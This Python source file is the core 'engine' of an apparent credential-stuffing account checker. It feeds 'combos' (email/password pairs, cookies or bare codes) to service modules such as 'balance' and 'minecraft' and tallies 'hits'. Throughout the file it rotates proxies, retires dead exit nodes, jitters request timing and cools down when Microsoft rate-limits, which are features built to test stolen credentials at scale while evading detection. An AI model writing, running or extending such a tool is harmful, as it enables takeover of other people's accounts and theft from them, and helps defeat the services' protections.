"""The engine: combos in, results out. One implementation, three frontends.

    engine = Engine(config)
    stats = engine.run(["balance", "minecraft"], combos)

Responsibilities
  * thread pool with per-thread pacing (jittered delay, not a fixed sleep),
  * proxy rotation + automatic retry when an exit node dies,
  * global cooldown when Microsoft starts returning 429,
  * storage (hits/resume/JSONL) and notifications,
  * one :class:`Progress` snapshot every ``general.update_interval`` seconds,
    emitted on the event bus so CLI, GUI and the bot show identical numbers.
"""
from __future__ import annotations

import queue
import threading
import time
from dataclasses import dataclass
from typing import Callable, Dict, Iterable, List, Optional, Sequence

from .config import Config, data_dir
from .core import (
    GLOBAL_BUS,
    EventBus,
    EventType,
    Pacer,
    ProxyExhausted,
    ProxyPool,
    RateLimited,
)
from .models import Combo, Progress, Result, Status
from .notify import Notifier
from .services import BaseModule, Ctx, resolve
from .services.base import AuthCache
from .storage import Storage


@dataclass
class Stats:
    total: int = 0
    done: int = 0
    valid: int = 0
    invalid: int = 0
    errors: int = 0
    hits: int = 0
    skipped: int = 0
    elapsed: float = 0.0
    cancelled: bool = False

    @property
    def cpm(self) -> float:
        return (self.done / self.elapsed * 60.0) if self.elapsed > 0 else 0.0

    def as_dict(self) -> Dict[str, float]:
        return {
            "total": self.total, "done": self.done, "valid": self.valid,
            "invalid": self.invalid, "errors": self.errors, "hits": self.hits,
            "skipped": self.skipped, "elapsed": round(self.elapsed, 1),
            "cpm": round(self.cpm, 1),
        }

    def line(self) -> str:
        return (
            f"{self.done}/{self.total} · valid {self.valid} · invalid {self.invalid} · "
            f"hits {self.hits} · errors {self.errors} · {self.cpm:.0f} cpm · {self.elapsed:.0f}s"
        )


class Engine:
    def __init__(self, config: Optional[Config] = None, bus: Optional[EventBus] = None,
                 logger: Optional[Callable[[str], None]] = None) -> None:
        self.config = config or Config.load()
        self.bus = bus or GLOBAL_BUS
        self.logger = logger or (lambda message: self.bus.log(message))
        self.ctx = Ctx(self.config, self.bus, None, AuthCache())
        self.pool = ProxyPool(self.config.proxy, logger=self.logger)
        self.ctx.proxy_pool = self.pool
        self.storage = Storage(
            self.config.general.output_dir,
            save_json=self.config.general.save_json,
            hits_file=self.config.general.hits_file,
            resume=self.config.general.resume,
        )
        self.notifier = Notifier(self.config.notify, self.bus)
        self.stats = Stats()
        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._started = 0.0

    # -- setup ------------------------------------------------------------ #
    def prepare(self, proxies: Optional[Sequence[str]] = None) -> int:
        if self.config.proxy.enabled:
            try:
                return self.pool.load(list(proxies) if proxies else None)
            except Exception as exc:  # noqa: BLE001
                self.logger(f"proxy pool failed: {type(exc).__name__}")
        return 0

    def cancel(self) -> None:
        self._stop.set()

    @property
    def cancelled(self) -> bool:
        return self._stop.is_set()

    # -- run -------------------------------------------------------------- #
    def run(
        self,
        modules: Iterable[BaseModule] | Sequence[str],
        combos: Sequence[Combo],
        *,
        threads: Optional[int] = None,
        resume: Optional[bool] = None,
        proxies: Optional[Sequence[str]] = None,
    ) -> Stats:
        selected = [m for m in modules] if modules else []
        if selected and isinstance(selected[0], str):
            selected = resolve(selected)  # type: ignore[arg-type]
        selected = [m for m in selected if isinstance(m, BaseModule)]
        if not selected:
            raise ValueError("no modules selected")

        if self.config.proxy.enabled and not len(self.pool):
            self.prepare(proxies)

        use_resume = self.config.general.resume if resume is None else resume
        jobs: "queue.Queue[tuple]" = queue.Queue()
        for combo in combos:
            code_only = not combo.password and not combo.cookies
            for module in selected:
                if code_only and module.needs_password:
                    continue          # bare code: only code modules apply
                if not code_only and not module.needs_password:
                    continue          # account combo: nitro etc. do not apply
                if use_resume and self.storage.already_done(module.name, combo.raw or combo.email):
                    continue
                jobs.put((combo, module))

        self.stats = Stats(total=jobs.qsize())
        self._stop.clear()
        self._started = time.time()
        self.notifier.start()
        self.bus.emit(EventType.STARTED, {
            "modules": [m.name for m in selected],
            "total": self.stats.total,
        })

        worker_count = max(1, min(int(threads or self.config.general.threads), max(1, self.stats.total) or 1))
        progress_thread = threading.Thread(target=self._progress_loop, daemon=True, name="progress")
        progress_thread.start()

        workers = [
            threading.Thread(target=self._worker, args=(jobs,), daemon=True, name=f"w{index}")
            for index in range(worker_count)
        ]
        for worker in workers:
            worker.start()
        for worker in workers:
            while worker.is_alive():
                worker.join(timeout=0.3)
                if self._stop.is_set():
                    break

        self.stats.elapsed = time.time() - self._started
        self.stats.cancelled = self._stop.is_set()
        self._stop.set()
        progress_thread.join(timeout=2)
        self.notifier.stop()
        self.bus.emit(
            EventType.CANCELLED if self.stats.cancelled else EventType.FINISHED,
            self.stats.as_dict(),
        )
        return self.stats

    # -- single ----------------------------------------------------------- #
    def run_one(self, module: BaseModule | str, combo: Combo) -> Result:
        target = resolve([module])[0] if isinstance(module, str) else module
        proxy = None
        if self.config.proxy.enabled and len(self.pool):
            try:
                proxy = self.pool.acquire()
            except ProxyExhausted:
                proxy = None
        result = target.run(combo, self.ctx, proxy)
        self.storage.save(result)
        self.notifier.push(result)
        self.bus.emit(EventType.RESULT, result)
        return result

    # -- worker ----------------------------------------------------------- #
    def _worker(self, jobs: "queue.Queue[tuple]") -> None:
        pacer = Pacer(self.config.general.delay_min, self.config.general.delay_max)
        max_errors = int(self.config.general.max_errors_before_stop or 0)
        consecutive_errors = 0

        while not self._stop.is_set():
            try:
                combo, module = jobs.get_nowait()
            except queue.Empty:
                return

            proxy = None
            if self.config.proxy.enabled and len(self.pool):
                try:
                    proxy = self.pool.acquire()
                except ProxyExhausted:
                    self.bus.log("proxy pool exhausted — check the proxy list", "warn")
                    proxy = None

            result = None
            for attempt in range(2):
                try:
                    result = module.run(combo, self.ctx, proxy)
                    break
                except RateLimited:
                    wait = 30.0
                    self.bus.log(f"rate limited — cooling down {wait:.0f}s", "warn")
                    time.sleep(wait)
                    result = module.fail(combo, RateLimited("429"), proxy or "")
                    break
                except Exception as exc:  # noqa: BLE001
                    if attempt == 0 and proxy:
                        self.pool.mark_dead(proxy)
                        try:
                            proxy = self.pool.acquire()
                        except ProxyExhausted:
                            proxy = None
                        continue
                    result = module.fail(combo, exc, proxy or "")
                    break
            if result is None:
                continue

            # proxy health feedback
            if proxy:
                if result.status == Status.ERROR and "proxy" in (result.detail or "").lower():
                    self.pool.mark_dead(proxy)
                elif result.status == Status.BLOCKED:
                    self.pool.mark_rate_limited(proxy)

            self._record(result)
            pacer.sleep()

            if result.status in (Status.VALID, Status.HIT):
                consecutive_errors = 0
            elif result.status in (Status.ERROR, Status.BLOCKED):
                consecutive_errors += 1
                if max_errors and consecutive_errors >= max_errors:
                    self.bus.log(f"{consecutive_errors} errors in a row — stopping", "warn")
                    self.cancel()
                    return

    def _record(self, result: Result) -> None:
        with self._lock:
            self.stats.done += 1
            if result.status == Status.VALID:
                self.stats.valid += 1
            elif result.status == Status.HIT:
                self.stats.hits += 1
                self.stats.valid += 1
            elif result.status == Status.INVALID:
                self.stats.invalid += 1
            elif result.status == Status.SKIPPED:
                self.stats.skipped += 1
            else:
                self.stats.errors += 1
            self.stats.elapsed = time.time() - self._started
        self.storage.save(result)
        self.notifier.push(result)
        self.bus.emit(EventType.RESULT, result)
        if result.status == Status.HIT:
            self.bus.emit(EventType.HIT, result)

    # -- progress --------------------------------------------------------- #
    def _progress_loop(self) -> None:
        interval = max(0.5, float(self.config.general.update_interval or 2.0))
        while not self._stop.is_set():
            snapshot = self.progress()
            self.bus.emit(EventType.PROGRESS, snapshot)
            slept = 0.0
            while slept < interval and not self._stop.is_set():
                time.sleep(0.2)
                slept += 0.2

    def progress(self) -> Progress:
        with self._lock:
            done = self.stats.done
            total = self.stats.total
            elapsed = max(0.001, time.time() - self._started)
            cpm = done / elapsed * 60.0 if done else 0.0
            remaining = max(0, total - done)
            eta = (remaining / cpm * 60.0) if cpm else 0.0
            return Progress(
                module="all",
                total=total,
                done=done,
                valid=self.stats.valid,
                invalid=self.stats.invalid,
                errors=self.stats.errors,
                hits=self.stats.hits,
                cpm=round(cpm, 1),
                elapsed=round(elapsed, 1),
                eta=round(eta, 1),
                running=not self._stop.is_set(),
            )
